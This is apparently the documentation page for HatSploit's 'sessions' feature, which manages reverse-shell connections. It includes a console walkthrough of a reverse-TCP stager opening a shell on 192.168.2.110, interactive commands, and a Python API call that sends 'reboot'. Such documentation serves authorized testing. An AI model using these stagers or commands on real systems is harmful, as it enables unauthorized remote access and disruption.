HatSploit sessions are handled connections (reverse shells) saved as images in storage. You can send commands to them, close them or interact with them.

For managing sessions, HatSploit has `sessions` command.

```
Usage: sessions <option> [arguments]

  -l, --list [session_platform]                   List all opened sessions
                                                  [for specified session platform].
  -i, --interact <session_platform> <session_id>  Interact with specified session.
  -c, --close <session_platform> <session_id>     Close specified session.
```

Sessions has type, platform and id. Type can be for example `shell` (simple shell connection). Platform can be for example `macos` or `windows` or also `iphoneos`.

## Opening Session

You cannot open a session manually, you can just use a module that handles a session after execution, for example `unix/stager/reverse_tcp`.

```
(hsf)> use exploit/unix/stager/reverse_tcp
[*] Using default payload unix/generic/bash_reverse_tcp...
(hsf: exploit: Reverse TCP Stager)> run
[*] Configuring unix/generic/bash_reverse_tcp payload...
[*] Generating payload...
[*] Listening on port 8888...
[*] Connecting to 192.168.2.110...
[*] Establishing connection...
[*] Listening on port 8888...
[*] Connecting to 192.168.2.110...
[*] Establishing connection...
[+] Session 0 opened!
(hsf: exploit: Reverse TCP Stager)> sessions -l
 
Opened Sessions (unix):
 
    ID    Type     Host             Port    
    --    ----     ----             ----    
    0     shell    192.168.2.110    8888    
 
(hsf: exploit: Reverse TCP Stager)> 
```

## Listing Sessions

For getting a list of all opened sessions, you can use `sessions -l`.

```
(hsf: exploit: Reverse TCP Stager)> sessions -l
 
Opened Sessions (unix):
 
    ID    Type     Host             Port    
    --    ----     ----             ----    
    0     shell    192.168.2.110    8888    
    1     shell    192.168.2.110    8888    
    2     shell    192.168.2.110    8888    
 
(hsf: exploit: Reverse TCP Stager)> 
```

## Closing Session

You can close an opened session just knowing its platform and id. Use `sessions -c <session_platform> <session_id>`.

## Interacting with Session

To interact with session, you can use `sessions -i <session_platform> <session_id>`.

```
(hsf: exploit: Reverse TCP Stager)> sessions -i unix 0
[*] Interacting with session 0...
[+] Interactive connection spawned!
[i] Type commands below.

sh -i
sh: no job control in this shell
sh-3.2$ whoami
enty8080
sh-3.2$ 
```

## Sessions API

For managing sessions from modules, you can use `hatsploit.base.sessions` for `hatsploit.base` Python API.

```python3
from hatsploit.base.sessions import Sessions

sessions = Sessions()
session = sessions.get_session('shell', 'unix', 0)

session.send_command("reboot")
session.close()
```